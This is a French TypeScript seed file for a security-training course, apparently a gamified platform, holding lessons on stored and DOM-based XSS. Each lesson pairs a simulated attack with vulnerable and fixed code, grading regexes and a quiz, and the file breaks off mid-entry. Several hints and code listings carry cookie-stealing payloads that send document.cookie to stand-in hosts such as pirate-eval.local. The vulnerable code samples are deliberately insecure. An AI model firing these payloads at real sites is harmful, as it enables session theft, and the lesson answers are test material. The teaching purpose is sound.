// Parcours 2 — « Sécurité Frontend & Navigateur » : 6 leçons (orders 8 à 13).
// Contenu 100 % simulé et pédagogique — conforme au contrat LeconSeed (prisma/data/types.ts).
import type { LeconSeed } from "../types";

export const parcours2Lecons: LeconSeed[] = [
  {
    slug: "xss-reflected-stored",
    title: "XSS — Script réfléchi et stocké",
    category: "Sécurité Frontend & Navigateur",
    difficulty: "DEBUTANT",
    xpReward: 150,
    estimatedMinutes: 20,
    order: 8,
    summary:
      "Injectez un script dans les commentaires d'un blog tech, faites exécuter votre code dans le navigateur des lecteurs pour simuler le vol de session, puis corrigez avec l'échappement HTML et une CSP stricte.",
    content: {
      contexte:
        "Le blog « TechTribune » affiche les commentaires de ses lecteurs sans les filtrer. Chaque visiteur de l'article exécute donc aveuglément ce que les autres ont écrit. Vous devez démontrer la faille en injectant un faux script de vol de cookie — dans cet environnement 100 % simulé, rien ne sort du laboratoire.",
      mission:
        "Faites s'exécuter votre script dans la page vue par les lecteurs : publiez un commentaire contenant une balise <script> (ou une image piégée onerror) qui simule l'exfiltration du cookie de session, puis corrigez le rendu côté serveur.",
      simulation: {
        siteUrl: "https://blog.techtribune.local/article/42-securite-2025",
        siteTitre: "TechTribune — Article",
        siteDescription:
          "« Top 5 des bonnes pratiques sécurité en 2025 » — 3 min de lecture. Partagez votre avis en commentaire.",
        type: "commentaires",
        bouton: "Publier le commentaire",
        emplacement: {
          nom: "commentaire",
          label: "Votre commentaire",
          placeholder: "Écrivez votre commentaire…",
        },
        articles: [
          { titre: "", auteur: "Sophie (rédaction)", date: "il y a 2 h", texte: "Très bon article ! Le point 3 mérite un développement sur les en-têtes CSP." },
          { titre: "", auteur: "Mehdi", date: "il y a 1 h", texte: "Je partage : depuis que j'ai activé la validation côté serveur, plus de soucis sur mon site." },
        ],
        champValidation: "commentaire",
        patternsReussite: ["<\\s*script", "<\\s*img[^>]*onerror", "<\\s*svg[^>]*onload", "<\\s*iframe"],
        messageSucces: "Un lecteur ouvre l'article… son navigateur exécute votre script : cookie de session exfiltré !",
        donneesExtraites: [
          "document.cookie capturé : sessionid=8f3kx9-a2v7-techtribune-42",
          "Faux serveur exfiltrateur : POST https://pirate-eval.local/vol (démo : aucune donnée réelle)",
          "Session du lecteur « Sophie » désormais contrôlable par l'attaquant",
        ],
        devtools: {
          methode: "GET",
          url: "https://blog.techtribune.local/article/42 (rechargement du lecteur)",
          statutSucces: 200,
          corpsSucces:
            "<article>…</article>\n<section class=\"commentaires\">\n  <p>Votre commentaire RENDU SANS ÉCHAPPEMENT : <script>fetch('https://pirate-eval.local/vol?c='+document.cookie)</script></p>\n</section>",
          statutEchec: 200,
          corpsEchec:
            "<article>…</article>\n<section class=\"commentaires\">\n  <p>Votre commentaire échappé : &lt;script&gt;…affiché comme du texte inoffensif…&lt;/script&gt;</p>\n</section>",
        },
      },
      sousLeCapot: {
        titreMono: "Arbre DOM du navigateur du lecteur — après le rechargement",
        explication:
          "Le serveur stocke le commentaire brut puis le réinjecte dans le HTML. Le navigateur du lecteur ne peut pas deviner que ce contenu est hostile : il l'exécute comme s'il venait du site lui-même. C'est la conférence de confiance trahie : origine fiable + contenu contrôlé par un tiers = exécution de script.",
        lignes: [
          { texte: "// Rendu HTML du serveur pour le lecteur", type: "commentaire" },
          { texte: "<section class=\"commentaires\">", type: "normal" },
          { texte: "  <p>Très bon article ! Le point 3…</p>", type: "normal" },
          { texte: "  <p>&lt;script&gt;…&lt;/script&gt;  ← correct : échappé, inoffensif</p>", type: "normal" },
          { texte: "  <p><script>fetch('https://pirate-eval.local/vol?c='+document.cookie)</script>", type: "injecte" },
          { texte: "  ↑ injecté BRUT : le navigateur l'exécute</p>", type: "injecte" },
          { texte: "</section>", type: "normal" },
          { texte: "", type: "normal" },
          { texte: "→ fetch(document.cookie) envoyé à pirate-eval.local (simulation)", type: "resultat" },
        ],
      },
      theorie: {
        titre: "XSS : la faille la plus répandue du web",
        paragraphs: [
          "Le XSS (Cross-Site Scripting) consiste à glisser du JavaScript hostile dans une page vue par d'autres utilisateurs. « Réfléchi », il voyage dans la requête elle-même (paramètre d'URL affiché tel quel, champ de recherche re-rendu). « Stocké », il persiste en base — dans un commentaire, un profil, un message — et frappe chaque visiteur de la page jusqu'à ce que la donnée soit purgée.",
          "Avec un XSS, l'attaquant hérite de l'identité du site dans le navigateur de la victime : lecture du cookie de session, détournement de formulaires, enregistrement des frappes clavier, appels aux API internes avec les droits de la victime. Le SameSite et l'attribut HttpOnly du cookie réduisent la casse, mais ne remplacent jamais le correctif : échapper le contenu au moment de l'affichage.",
          "La défense en profondeur combine : échappement contextuel systématique à la sortie (HTML, attribut, JS, URL), assainissement à l'entrée pour le HTML légitime (par exemple DOMPurify côté serveur), et une Politique de Sécurité du Contenu (CSP) stricte qui interdit l'exécution de scripts inline et non listés.",
          "Côté références officielles : « CWE-79 : Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting') » décrit précisément la faille, classée « OWASP Top 10 : A03:2021 – Injection ». C'est la vulnérabilité la plus fréquemment signalée du web depuis des années : toute donnée réaffichée doit être considérée comme un point d'injection potentiel, même « validée à l'entrée ».",
        ],
        impact: [
          "IBM Cost of a Data Breach 2024 : coût moyen d'une violation de données 4,88 M$ — les applications web figurent parmi les vecteurs d'accès initial les plus exploités.",
          "RGPD (art. 33 et 34) : des sessions volées donnant accès à des données personnelles constituent une violation notifiable sous 72 h à la CNIL — amende encourue jusqu'à 20 M€ ou 4 % du chiffre d'affaires mondial.",
          "XSS stocké = attaque en série : 100 % des visiteurs d'une page contaminée exécutent la charge jusqu'au retrait de la donnée — un blog de 50 000 lecteurs mensuels devient un botnet de navigateurs en un seul commentaire.",
          "Blocage Google Safe Browsing : un site signalé perd l'essentiel de son trafic en quelques heures et voit sa réputation durablement entamée — le coût réputationnel dépasse largement celui du correctif.",
        ],
        codes: [
          {
            langage: "nodejs",
            titreVulnere: "Vulnérable — commentaire réaffiché brut (Express)",
            codeVulnere:
              "app.get('/article/42', (req, res) => {\n  const commentaires = db.commentairesParArticle(42);\n  let html = '<section class=\"commentaires\">';\n  for (const c of commentaires) {\n    html += `<p>${c.auteur} : ${c.texte}</p>`; // texte injecté BRUT\n  }\n  html += '</section>';\n  res.send(html);\n});",
            titreSecurise: "Sécurisé — échappement HTML + CSP",
            codeSecurise:
              "import { escapeHtml } from './utils.js';\n\napp.get('/article/42', (req, res) => {\n  const commentaires = db.commentairesParArticle(42);\n  let html = '<section class=\"commentaires\">';\n  for (const c of commentaires) {\n    // Échappement à l'AFFICHAGE, même si les données semblent propres\n    html += `<p>${escapeHtml(c.auteur)} : ${escapeHtml(c.texte)}</p>`;\n  }\n  html += '</section>';\n  res.set('Content-Security-Policy',\n    \"default-src 'self'; script-src 'self'; object-src 'none'\");\n  res.set('X-Content-Type-Options', 'nosniff');\n  res.send(html);\n});",
          },
          {
            langage: "php",
            titreVulnere: "Vulnérable — echo sans htmlspecialchars",
            codeVulnere:
              "<?php\n$commentaires = $pdo->query('SELECT auteur, texte FROM commentaires WHERE article_id = 42')->fetchAll();\n?>\n<section class=\"commentaires\">\n<?php foreach ($commentaires as $c): ?>\n  <p><?= $c['auteur'] ?> : <?= $c['texte'] ?></p>\n<?php endforeach; ?>\n</section>",
            titreSecurise: "Sécurisé — htmlspecialchars avec ENT_QUOTES",
            codeSecurise:
              "<?php\n$commentaires = $pdo->query('SELECT auteur, texte FROM commentaires WHERE article_id = 42')->fetchAll();\nheader(\"Content-Security-Policy: default-src 'self'; script-src 'self'\");\n?>\n<section class=\"commentaires\">\n<?php foreach ($commentaires as $c): ?>\n  <p><?= htmlspecialchars($c['auteur'], ENT_QUOTES, 'UTF-8') ?>\n     : <?= htmlspecialchars($c['texte'], ENT_QUOTES, 'UTF-8') ?></p>\n<?php endforeach; ?>\n</section>",
          },
          {
            langage: "python",
            titreVulnere: "Vulnérable — Jinja2 avec |safe",
            codeVulnere:
              "@app.get('/article/42')\ndef article_42(request):\n    commentaires = Commentaire.objects.filter(article_id=42)\n    return render(request, 'article.html', {'commentaires': commentaires})\n\n# article.html — DANGEREUX : le filtre |safe désactive l'échappement\n# {% for c in commentaires %}\n#   <p>{{ c.auteur }} : {{ c.texte|safe }}</p>\n# {% endfor %}",
            titreSecurise: "Sécurisé — auto-échappement Jinja2 conservé",
            codeSecurise:
              "@app.get('/article/42')\ndef article_42(request):\n    commentaires = Commentaire.objects.filter(article_id=42)\n    return render(request, 'article.html', {'commentaires': commentaires})\n\n# article.html — l'auto-échappement de Jinja2 est actif par défaut\n# {% for c in commentaires %}\n#   <p>{{ c.auteur }} : {{ c.texte }}</p>\n# {% endfor %}\n\n# settings.py — durcissement CSP (django-csp)\n# CSP_DEFAULT_SRC = (\"'self'\",)\n# CSP_SCRIPT_SRC = (\"'self'\",)",
          },
          {
            langage: "java",
            titreVulnere: "Vulnérable — JSP avec out.println brut",
            codeVulnere:
              "<% // article.jsp — vulnérable\nfor (Commentaire c : commentaires) {\n    out.println(\"<p>\" + c.getAuteur() + \" : \" + c.getTexte() + \"</p>\");\n}\n%>",
            titreSecurise: "Sécurisé — échappement JSTL c:out + CSP globale",
            codeSecurise:
              "<%-- article.jsp — sécurisé : c:out échappe par défaut --%>\n<c:forEach var=\"c\" items=\"${commentaires}\">\n  <p><c:out value=\"${c.auteur}\" /> : <c:out value=\"${c.texte}\" /></p>\n</c:forEach>\n\n<%-- web.xml — en-tête CSP global via filtre --%>\n<filter>\n  <filter-name>CspFilter</filter-name>\n  <filter-class>com.techttribune.CspFilter</filter-class>\n</filter>\n<%-- CspFilter émet : Content-Security-Policy: default-src 'self'; script-src 'self' --%>",
          },
        ],
      },
      remediation: {
        explication:
          "Corrigez le rendu des commentaires dans l'éditeur : échappez le texte avant de l'injecter dans le HTML et ajoutez une CSP stricte. Les tests vérifient l'absence d'interpolation brute et la présence d'un échappement explicite.",
        codeVulnere: {
          nodejs:
            "app.get('/article/42', (req, res) => {\n  const commentaires = db.commentairesParArticle(42);\n  let html = '<section class=\"commentaires\">';\n  for (const c of commentaires) {\n    // TODO CORRIGE : interpolation brute = XSS stocké\n    html += `<p>${c.auteur} : ${c.texte}</p>`;\n  }\n  html += '</section>';\n  res.send(html);\n});",
          php:
            "<?php\n$commentaires = $pdo->query('SELECT auteur, texte FROM commentaires WHERE article_id = 42')->fetchAll();\n?>\n<section class=\"commentaires\">\n<?php foreach ($commentaires as $c): ?>\n  <!-- TODO CORRIGE : sortie brute = XSS stocké -->\n  <p><?= $c['auteur'] ?> : <?= $c['texte'] ?></p>\n<?php endforeach; ?>\n</section>",
          python:
            "@app.get('/article/42')\ndef article_42(request):\n    commentaires = Commentaire.objects.filter(article_id=42)\n    return render(request, 'article.html', {'commentaires': commentaires})\n\n# article.html — TODO CORRIGE : le filtre |safe désactive l'échappement\n# {% for c in commentaires %}\n#   <p>{{ c.auteur }} : {{ c.texte|safe }}</p>\n# {% endfor %}",
          java:
            "<% // article.jsp — TODO CORRIGE : sortie brute = XSS stocké\nfor (Commentaire c : commentaires) {\n    out.println(\"<p>\" + c.getAuteur() + \" : \" + c.getTexte() + \"</p>\");\n}\n%>",
        },
        codeSolution: {
          nodejs:
            "import { escapeHtml } from './utils.js';\n\napp.get('/article/42', (req, res) => {\n  const commentaires = db.commentairesParArticle(42);\n  let html = '<section class=\"commentaires\">';\n  for (const c of commentaires) {\n    html += `<p>${escapeHtml(c.auteur)} : ${escapeHtml(c.texte)}</p>`;\n  }\n  html += '</section>';\n  res.set('Content-Security-Policy', \"default-src 'self'; script-src 'self'; object-src 'none'\");\n  res.send(html);\n});",
          php:
            "<?php\n$commentaires = $pdo->query('SELECT auteur, texte FROM commentaires WHERE article_id = 42')->fetchAll();\nheader(\"Content-Security-Policy: default-src 'self'; script-src 'self'\");\n?>\n<section class=\"commentaires\">\n<?php foreach ($commentaires as $c): ?>\n  <p><?= htmlspecialchars($c['auteur'], ENT_QUOTES, 'UTF-8') ?>\n     : <?= htmlspecialchars($c['texte'], ENT_QUOTES, 'UTF-8') ?></p>\n<?php endforeach; ?>\n</section>",
          python:
            "@app.get('/article/42')\ndef article_42(request):\n    commentaires = Commentaire.objects.filter(article_id=42)\n    return render(request, 'article.html', {'commentaires': commentaires})\n\n# article.html — l'auto-échappement est conservé (pas de |safe)\n# {% for c in commentaires %}\n#   <p>{{ c.auteur }} : {{ c.texte }}</p>\n# {% endfor %}\n\n# settings.py — CSP stricte (django-csp)\n# CSP_DEFAULT_SRC = (\"'self'\",)\n# CSP_SCRIPT_SRC = (\"'self'\",)",
          java:
            "<%-- article.jsp — sécurisé avec JSTL --%>\n<c:forEach var=\"c\" items=\"${commentaires}\">\n  <p><c:out value=\"${c.auteur}\" /> : <c:out value=\"${c.texte}\" /></p>\n</c:forEach>\n\n<%-- web.xml — filtre CSP global --%>\n<filter>\n  <filter-name>CspFilter</filter-name>\n  <filter-class>com.techttribune.CspFilter</filter-class>\n</filter>",
        },
        tests: {
          nodejs: [
            { description: "Aucune interpolation brute des données dans le HTML", type: "interdit", pattern: "\\$\\{(c\\.texte|c\\.auteur|texte|commentaire)\\}" },
            { description: "Échappement HTML explicite avant l'affichage", type: "requis", pattern: "escapeHtml\\s*\\(|escape\\s*\\(|sanitize" },
            { description: "En-tête Content-Security-Policy défini", type: "requis", pattern: "Content-Security-Policy" },
          ],
          php: [
            { description: "Aucune sortie PHP brute des données", type: "interdit", pattern: "<\\?=\\s*\\$(c\\[|commentaire|texte)" },
            { description: "htmlspecialchars (ou équivalent) sur chaque affichage", type: "requis", pattern: "htmlspecialchars\\s*\\(|htmlentities\\s*\\(" },
            { description: "En-tête Content-Security-Policy défini", type: "requis", pattern: "Content-Security-Policy" },
          ],
          python: [
            { description: "Aucun filtre |safe (ou mark_safe) sur du contenu utilisateur", type: "interdit", pattern: "\\|\\s*safe|mark_safe\\s*\\(" },
            { description: "Échappement conservé (auto-échappement Jinja2 ou escape() explicite)", type: "requis", pattern: "\\{\\{\\s*c\\.(texte|auteur)\\s*\\}\\}|escape\\s*\\(|nl2br" },
            { description: "Durcissement CSP configuré (django-csp ou en-tête explicite)", type: "requis", pattern: "CSP_|Content-Security-Policy" },
          ],
          java: [
            { description: "Aucune concaténation brute dans out.println", type: "interdit", pattern: "println\\s*\\(\\s*\"<p>\"\\s*\\+\\s*(c\\.get|texte|commentaire)" },
            { description: "Échappement JSTL (c:out) ou OWASP Encoder", type: "requis", pattern: "c:out|Encode\\.forHtml|escapeHtml" },
            { description: "En-tête CSP global défini (filtre ou en-tête explicite)", type: "requis", pattern: "Content-Security-Policy|CspFilter" },
          ],
        },
      },
      indices: [
        "Le blog réaffiche les commentaires sans le moindre filtre : tout HTML que vous publiez est interprété par le navigateur de chaque lecteur.",
        "La balise <script> est la voie directe, mais les gestionnaires d'événements inline marchent aussi : une image cassée déclenche onerror dès le rendu.",
        "Payload exact : <script>fetch('https://pirate-eval.local/vol?c=' + document.cookie)</script> — variante équivalente : <img src=x onerror=\"fetch('https://pirate-eval.local/vol?c=' + document.cookie)\"> — le cookie de session part vers le faux serveur d'exfiltration.",
      ],
      memo:
        "# Mémo — XSS (Cross-Site Scripting)\n\n## Familles\n- **Réfléchi** : la charge vient de la requête courante (paramètre URL, champ de recherche).\n- **Stocké** : la charge est persistée (commentaire, profil) et touche tous les visiteurs.\n- **DOM-based** : le JavaScript client écrit innerHTML avec des données contrôlées — voir la leçon suivante.\n\n## Payloads de démonstration\n- `<script>alert(1)</script>`\n- `<img src=x onerror=alert(1)>`\n- `<svg onload=alert(1)>`\n- Vol de cookie : `fetch('https://attaquant.tld/vol?c=' + document.cookie)`\n\n## Défense\n1. **Échappement contextuel à la sortie** : HTML (&lt;), attribut, JS, URL — toujours au moment de l'affichage.\n2. **Assainir le HTML légitime** côté serveur (DOMPurify / sanitize-html).\n3. **CSP stricte** : script-src 'self' sans 'unsafe-inline', object-src 'none'.\n4. **Cookies durcis** : HttpOnly (invisibles au JavaScript), Secure, SameSite=Lax/Strict.\n5. **Frameworks modernes** : React/Vue/Angular échappent par défaut — jamais dangerouslySetInnerHTML sur du contenu utilisateur.\n\n## Références officielles\n> OWASP Top 10 : A03:2021 – Injection\n> CWE-79 : Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting')\n> OWASP Cheat Sheet Series : « Cross Site Scripting Prevention Cheat Sheet »\n\n## Chiffres à retenir\n> IBM Cost of a Data Breach 2024 : 4,88 M$ de coût moyen par violation de données.\n> RGPD : violation notifiable sous 72 h — amende encourue jusqu'à 20 M€ ou 4 % du chiffre d'affaires mondial.\n\n## Réflexe Blue Team\n> Toute donnée utilisateur réaffichée sans échappement est une injection potentielle, même « connue » et « validée » à l'entrée.",
    },
    quiz: [
      {
        question: "Quelle est la différence entre XSS réfléchi et XSS stocké ?",
        options: [
          "Le réfléchi concerne les requêtes GET, le stocké les requêtes POST",
          "Le réfléchi voyage dans la requête courante ; le stocké est persisté en base et frappe chaque visiteur",
          "Le réfléchi s'exécute côté serveur, le stocké côté client",
          "Aucune différence, ce sont deux noms du même vecteur",
        ],
        correctIndex: 1,
        explanation:
          "Réfléchi : la charge transite par la requête (URL, champ) et n'atteint que ceux qui déclenchent le lien. Stocké : elle est enregistrée (commentaire, profil) puis s'exécute pour chaque visiteur de la page — c'est le cas ici avec les commentaires du blog.",
      },
      {
        question: "Que permet un XSS à un attaquant ?",
        options: [
          "Uniquement modifier le texte affiché sur la page",
          "Exécuter du JavaScript avec l'identité du site dans le navigateur des victimes : voler sessions, clavier, appels API",
          "Lire directement les fichiers du serveur",
          "Déchiffrer les mots de passe stockés en base",
        ],
        correctIndex: 1,
        explanation:
          "Le script s'exécute dans l'origine du site de confiance : lecture du DOM, cookies accessibles (non HttpOnly), interception des saisies, appels aux API internes avec les droits de la victime. Le serveur lui-même n'est pas compromis : c'est le navigateur de la victime qui l'est.",
      },
      {
        question: "À quel moment faut-il échapper les données utilisateur ?",
        options: [
          "À l'entrée, avant stockage, une seule fois",
          "À la sortie, au moment de l'insertion dans le contexte cible (HTML, attribut, URL, JS)",
          "Jamais si le navigateur est à jour",
          "Uniquement sur les sites à fort trafic",
        ],
        correctIndex: 1,
        explanation:
          "L'échappement dépend du contexte de sortie — HTML, attribut, JavaScript ou URL — connu seulement au moment de l'affichage. Échapper à l'entrée casse les données légitimes et ne couvre pas tous les contextes de sortie.",
      },
      {
        question: "Pourquoi l'attribut HttpOnly sur les cookies de session ?",
        options: [
          "Il empêche l'envoi du cookie vers d'autres domaines",
          "Il rend le cookie inaccessible en lecture depuis JavaScript, réduisant le vol par XSS",
          "Il chiffre le cookie côté serveur",
          "Il force le renouvellement du cookie à chaque requête",
        ],
        correctIndex: 1,
        explanation:
          "HttpOnly masque le cookie à document.cookie et aux requêtes JavaScript : le vol direct de session devient impossible. Le XSS reste néanmoins dangereux (actions effectuées avec la session), d'où l'importance de l'échappement et de la CSP.",
      },
    ],
  },
  {
    slug: "dom-xss-advanced",
    title: "DOM-Based XSS — Les pièges cachés du JavaScript moderne",
    category: "Sécurité Frontend & Navigateur",
    difficulty: "INTERMEDIAIRE",
    xpReward: 200,
    estimatedMinutes: 20,
    order: 9,
    summary:
      "Exploitez le fragment # d'une page SaaS qui écrit location.hash dans innerHTML : exécutez votre code sans la moindre trace serveur, puis corrigez avec textContent, DOMPurify et une CSP sans 'unsafe-inline'.",
    content: {
      contexte:
        "Le SaaS « OrbitDesk » personnalise sa page /profile : le JavaScript client lit le fragment d'URL (location.hash) et l'écrit dans la zone de bienvenue via innerHTML. Ce flux ne traverse jamais le serveur — ni WAF, ni journal, aucun filtre. Vous allez démontrer que ce confort d'affichage est un puits d'injection complet (environnement 100 % simulé, aucune donnée réelle).",
      mission:
        "Forgez un fragment # qui s'auto-exécute dans la page OrbitDesk : injectez une balise img cassée dont l'événement onerror simule la capture du cookie de session — sans générer la moindre requête détectable côté serveur.",
      simulation: {
        siteUrl: "https://orbitdesk.local/profile",
        siteTitre: "OrbitDesk — Mon profil",
        siteDescription:
          "Espace personnel du SaaS : « Bienvenue <votre nom> » — message assemblé côté client depuis le fragment d'URL.",
        type: "url",
        bouton: "Naviguer vers cette URL",
        url: {
          urlDepart: "https://orbitdesk.local/profile#Camille",
          reponseLegitime: "Page profil affichée — message de bienvenue personnalisé.",
        },
        champValidation: "url",
        patternsReussite: ["<img[^>]*onerror", "<svg[^>]*onload", "javascript:"],
        messageSucces:
          "Le code s'est exécuté dans le DOM d'OrbitDesk : le fragment ne quitte jamais le navigateur — aucun log serveur, aucune alerte, et pourtant la session est compromise !",
        donneesExtraites: [
          "document.cookie capturé : session=od-7721-orbitdesk (simulation)",
          "Flux 100 % client : location.hash → decodeURIComponent → innerHTML — aucune requête vers le serveur",
          "Le sink innerHTML a créé un nœud <img src=x> dont onerror a exécuté votre code",
          "Ni WAF ni journal d'accès ne mentionnent l'attaque : le payload transitait après le #",
        ],
        devtools: {
          methode: "GET",
          url: "https://orbitdesk.local/profile (le fragment après # n'est jamais transmis au serveur)",
          statutSucces: 200,
          corpsSucces:
            "<div id=\"welcome\">…</div>\n<script>\n  document.getElementById(\"welcome\").innerHTML =\n    \"Bienvenue \" + decodeURIComponent(location.hash.slice(1));\n</script>\n\n← le serveur livre ce code tel quel : c'est le navigateur qui l'exécute sur le fragment",
          statutEchec: 200,
          corpsEchec:
            "<div id=\"welcome\">…</div>\n<script>\n  document.getElementById(\"welcome\").textContent =\n    \"Bienvenue \" + decodeURIComponent(location.hash.slice(1));\n</script>\n\n← textContent insère du TEXTE : le payload s'affiche tel quel, inoffensif",
        },
      },
      sousLeCapot: {
        titreMono: "Flux source → sink dans le navigateur de la victime (OrbitDesk)",
        explication:
          "Une « source » de l'API DOM (location.hash) alimente directement un « puits » d'exécution (innerHTML). Le serveur n'intervient pas : c'est le navigateur qui transforme votre chaîne en nœud <img>, puis déclenche onerror dès que src=x échoue. La session est exfiltrée depuis l'origine orbitdesk.local.",
        lignes: [
          { texte: "// script inline servi par https://orbitdesk.local/profile", type: "commentaire" },
          { texte: "const fragment = location.hash.slice(1);   // SOURCE : contrôle total de l'attaquant", type: "normal" },
          { texte: "const nom = decodeURIComponent(fragment);   // décodage : n'assainit RIEN", type: "normal" },
          { texte: "document.getElementById(\"welcome\").innerHTML = \"Bienvenue \" + nom;", type: "injecte" },
          { texte: "  ↑ SINK : innerHTML analyse la chaîne comme du HTML", type: "injecte" },
          { texte: "", type: "normal" },
          { texte: "# → <img src=x onerror=alert(document.cookie)>", type: "injecte" },
          { texte: "  ↑ devient un vrai nœud <img> : src=x échoue → onerror s'exécute", type: "injecte" },
          { texte: "", type: "normal" },
          { texte: "→ code exécuté avec l'origine orbitdesk.local — cookie de session accessible (simulation)", type: "resultat" },
        ],
      },
      theorie: {
        titre: "DOM-Based XSS : sources et puits du JavaScript moderne",
        paragraphs: [
          "Dans le XSS « DOM-based », la charge ne traverse jamais le serveur : la source de données est une API du navigateur — location.hash, location.search, document.referrer, window.name, localStorage, voire un message entrant postMessage — et le sink est une API d'écriture dangereuse. Entre les deux, aucune validation : le navigateur exécute ce que le développeur lui demande d'écrire.",
          "Les puits les plus courants : innerHTML et outerHTML (analyse HTML complète), eval() et setTimeout('…') (exécution directe), document.write(), les URL javascript:, l'attribut srcdoc d'une iframe, et côté React le fameux dangerouslySetInnerHTML qui court-circuite l'échappement automatique du JSX. Toute donnée externe arrivant dans ces APIs sans assainissement constitue une injection « CWE-79 : Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting') », rattachée à « OWASP Top 10 : A03:2021 – Injection ».",
          "Pourquoi c'est insidieux : le fragment (#…) n'est jamais envoyé au serveur, donc ni WAF, ni logs d'accès, ni sondes réseau ne voient l'attaque. Les scanners qui ne testent que les paramètres de requête la ratent en grande partie ; seuls les analyseurs pilotés par navigateur (flux DOM réels) la détectent de manière fiable.",
          "Le correctif tient en trois couches : préférer textContent — qui n'analyse jamais le HTML — quand on affiche du texte ; assainir explicitement avec DOMPurify si du HTML légitime est vraiment nécessaire ; verrouiller l'environnement avec une CSP sans 'unsafe-inline', qui neutralise la majorité des payloads même en cas de régression du code.",
        ],
        impact: [
          "IBM Cost of a Data Breach 2024 : 4,88 M$ de coût moyen par intrusion — un keylogger injecté dans le DOM capture identifiants et secondes facteurs en continu.",
          "RGPD : un enregistreur de frappes qui capte des données personnelles est une violation notifiable sous 72 h — amende encourue jusqu'à 20 M€ ou 4 % du chiffre d'affaires mondial.",
          "Mandiant M-Trends 2024 : temps médian de détection d'une intrusion supérieur à 10 jours — un payload invisible côté serveur reste en place bien plus longtemps.",
          "Phishing interne : un faux formulaire de reconnexion injecté dans l'application de confiance capte les identifiants de tous les visiteurs d'une page partagée — taux de compromission proche de 100 % des utilisateurs concernés.",
        ],
        codes: [
          {
            langage: "nodejs",
            titreVulnere: "Vulnérable — innerHTML sur le fragment (page servie par Express)",
            codeVulnere:
              "app.get('/profile', (req, res) => {\n  res.send(`\n    <div id=\"welcome\">Chargement…</div>\n    <script>\n      document.getElementById(\"welcome\").innerHTML =\n        \"Bienvenue \" + decodeURIComponent(location.hash.slice(1));\n    </script>\n  `);\n});",
            titreSecurise: "Sécurisé — textContent / DOMPurify + CSP stricte",
            codeSecurise:
              "import DOMPurify from 'dompurify';\n\n// Cas 1 : afficher du TEXTE → textContent (choix par défaut, faille impossible)\ndocument.getElementById(\"welcome\").textContent =\n  \"Bienvenue \" + decodeURIComponent(location.hash.slice(1));\n\n// Cas 2 : du HTML légitime est indispensable → assainir explicitement\ndocument.getElementById(\"panneau\").innerHTML = DOMPurify.sanitize(donneesHtml);\n\n// En-tête livré par le serveur, sans 'unsafe-inline' :\n// Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'",
          },
          {
            langage: "php",
            titreVulnere: "Vulnérable — profil.php avec innerHTML côté client",
            codeVulnere:
              "<?php // profil.php — vulnérable\n?>\n<div id=\"welcome\">Chargement…</div>\n<script>\n  document.getElementById(\"welcome\").innerHTML =\n    \"Bienvenue \" + decodeURIComponent(location.hash.slice(1));\n</script>",
            titreSecurise: "Sécurisé — CSP + script externe + textContent",
            codeSecurise:
              "<?php\nheader(\"Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'\");\n?>\n<div id=\"welcome\">Chargement…</div>\n<script src=\"/js/profil.js\"></script>\n<?php // js/profil.js — textContent n'analyse jamais le HTML :\n// document.getElementById(\"welcome\").textContent =\n//   \"Bienvenue \" + decodeURIComponent(location.hash.slice(1));\n?>",
          },
          {
            langage: "python",
            titreVulnere: "Vulnérable — template Django avec innerHTML",
            codeVulnere:
              "# profile/views.py — vulnérable (le danger est dans le template)\ndef profil(request):\n    return render(request, 'profil.html')\n\n# templates/profil.html — DANGEREUX :\n# <div id=\"welcome\"></div>\n# <script>\n#   document.getElementById(\"welcome\").innerHTML =\n#     \"Bienvenue \" + decodeURIComponent(location.hash.slice(1));\n# </script>",
            titreSecurise: "Sécurisé — script statique textContent + CSP (django-csp)",
            codeSecurise:
              "# templates/profil.html — script externe + textContent :\n# <div id=\"welcome\"></div>\n# <script src=\"{% static 'js/profil.js' %}\"></script>\n\n# js/profil.js — textContent n'analyse jamais le HTML :\n# document.getElementById(\"welcome\").textContent =\n#   \"Bienvenue \" + decodeURIComponent(location.hash.slice(1));\n\n# settings.py — CSP stricte (django-csp)\nCSP_DEFAULT_SRC = (\"'self'\",)\nCSP_SCRIPT_SRC = (\"'self'\",)\nCSP_OBJECT_SRC = (\"'none'\",)",
          },
          {
            langage: "java",
            titreVulnere: "Vulnérable — profil.jsp avec innerHTML",
            codeVulnere:
              "<%-- profil.jsp — vulnérable --%>\n<div id=\"welcome\"></div>\n<script>\n  document.getElementById(\"welcome\").innerHTML =\n    \"Bienvenue \" + decodeURIComponent(location.hash.slice(1));\n</script>",
            titreSecurise: "Sécurisé — script externe + textContent + CSP via filtre",
            codeSecurise:
              "<%-- profil.jsp — sécurisé --%>\n<div id=\"welcome\"></div>\n<script src=\"/js/profil.js\"></script>\n\n<%-- js/profil.js — textContent n'analyse jamais le HTML : --%>\n<%-- document.getElementById(\"welcome\").textContent =\n       \"Bienvenue \" + decodeURIComponent(location.hash.slice(1)); --%>\n\n<%-- web.xml — en-tête CSP global via filtre : --%>\n<%-- Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none' --%>",
          },
        ],
      },
      remediation: {
        explication:
          "Corrigez le script de la page profil : remplacez innerHTML par textContent (ou assainissez avec DOMPurify si du HTML est indispensable) et ajoutez une CSP sans 'unsafe-inline'. Les tests vérifient l'absence de sink dangereux et la présence d'un affichage sûr.",
        codeVulnere: {
          nodejs:
            "// Page profil servie par Express — TODO CORRIGE : sink innerHTML sur le fragment\napp.get('/profile', (req, res) => {\n  res.send(`\n    <div id=\"welcome\">Chargement…</div>\n    <script>\n      document.getElementById(\"welcome\").innerHTML =\n        \"Bienvenue \" + decodeURIComponent(location.hash.slice(1));\n    </script>\n  `);\n});",
          php:
            "<?php // profil.php — TODO CORRIGE : sink innerHTML sur le fragment\n?>\n<div id=\"welcome\">Chargement…</div>\n<script>\n  document.getElementById(\"welcome\").innerHTML =\n    \"Bienvenue \" + decodeURIComponent(location.hash.slice(1));\n</script>",
          python:
            "# profile/views.py — TODO CORRIGE : sink innerHTML sur le fragment (template profil.html)\ndef profil(request):\n    return render(request, 'profil.html')\n\n# templates/profil.html — DANGEREUX :\n# <div id=\"welcome\"></div>\n# <script>\n#   document.getElementById(\"welcome\").innerHTML =\n#     \"Bienvenue \" + decodeURIComponent(location.hash.slice(1));\n# </script>",
          java:
